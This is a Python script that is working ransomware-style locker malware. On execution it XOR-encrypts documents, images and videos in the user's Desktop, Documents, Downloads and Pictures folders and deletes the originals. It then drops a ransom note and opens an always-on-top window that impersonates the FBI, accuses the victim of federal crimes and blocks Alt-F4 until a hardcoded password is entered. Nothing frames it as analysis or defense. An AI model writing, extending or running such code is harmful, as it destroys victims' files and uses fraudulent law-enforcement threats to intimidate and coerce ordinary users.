import os
import tkinter as tk
from tkinter import messagebox
import threading

target_extensions = ['.txt', '.jpg', '.png', '.pdf', '.docx', '.xlsx', '.mp4']
encrypted_files = []
password = "UNLOCK2024"
xor_key = 0xAA  

def xor_encrypt_decrypt(data):
    return bytes([b ^ xor_key for b in data])

def encrypt_file(filepath):
    with open(filepath, 'rb') as f:
        data = f.read()
    encrypted_data = xor_encrypt_decrypt(data)
    enc_path = filepath + '.fbi_locked'
    with open(enc_path, 'wb') as f:
        f.write(encrypted_data)
    os.remove(filepath)
    encrypted_files.append((filepath, enc_path))

def decrypt_file(enc_path, original_path):
    with open(enc_path, 'rb') as f:
        encrypted_data = f.read()
    decrypted_data = xor_encrypt_decrypt(encrypted_data)
    with open(original_path, 'wb') as f:
        f.write(decrypted_data)
    os.remove(enc_path)

def walk_and_encrypt(start_path):
    for root, _, files in os.walk(start_path):
        for file in files:
            if any(file.lower().endswith(ext) for ext in target_extensions):
                encrypt_file(os.path.join(root, file))

target_dirs = [
    os.path.expanduser("~/Desktop"),
    os.path.expanduser("~/Documents"),
    os.path.expanduser("~/Downloads"),
    os.path.expanduser("~/Pictures")
]

for d in target_dirs:
    if os.path.exists(d):
        walk_and_encrypt(d)


with open(os.path.expanduser("~/Desktop/FBI_LOCKED_README.txt"), "w") as f:
    f.write("YOUR FILES HAVE BEEN LOCKED BY FBI\n\n")
    f.write("Reason: Unauthorized access to restricted government networks.\n")
    f.write("Your IP address has been logged.\n\n")
    f.write("To unlock your files, enter the correct password.\n")
    f.write("Password: \n")
    f.write("Type the password in the popup window.\n")

def create_gui():
    root = tk.Tk()
    root.title("FBI - Cyber Crime Division")
    root.geometry("750x550")
    root.configure(bg='darkblue')
    root.attributes("-topmost", True)

    fbi_label = tk.Label(root, text="■■■■ FBI ■■■■", fg="white", bg="darkblue",
                         font=("Arial", 26, "bold"))
    fbi_label.pack(pady=20)

    warning_text = """YOUR DEVICE HAS BEEN LOCKED BY THE FBI

REASONS:
- Illegal access to classified systems
- Distribution of malicious software
- Violation of 18 U.S.C. § 1030 (Computer Fraud and Abuse Act)

CASE ID: FBI-9273-XD42
IP ADDRESS: 192.168.12.47 (logged)
DATE: 2025-06-01

YOUR PERSONAL FILES (Documents, Images, PDFs) HAVE BEEN ENCRYPTED.

TO UNLOCK YOUR FILES, ENTER THE UNLOCK PASSWORD IN THE FIELD BELOW.

ATTEMPTING TO CLOSE THIS WINDOW WILL NOT RESTORE YOUR FILES.

FBI Cyber Division
"""

    text_box = tk.Label(root, text=warning_text, fg="red", bg="black",
                        font=("Courier", 10), justify="left", padx=20, pady=20)
    text_box.pack(pady=10)

    password_entry = tk.Entry(root, show="*", font=("Arial", 14), width=30)
    password_entry.pack(pady=10)

    def unlock_files():
        if password_entry.get() == password:
            for original, encrypted in encrypted_files:
                try:
                    decrypt_file(encrypted, original)
                except:
                    pass
            messagebox.showinfo("Success", "All files have been restored.\nThe FBI lock has been removed.")
            root.destroy()
            os._exit(0)
        else:
            messagebox.showerror("Access Denied", "Wrong password.\nYour files remain locked.")

    unlock_btn = tk.Button(root, text="UNLOCK FILES", command=unlock_files,
                           bg="red", fg="white", font=("Arial", 12, "bold"))
    unlock_btn.pack(pady=20)

    def disable_alt_f4(event):
        return "break"

    root.bind("<Alt-F4>", disable_alt_f4)
    root.mainloop()

if __name__ == "__main__":
    gui_thread = threading.Thread(target=create_gui)
    gui_thread.start()
    gui_thread.join()
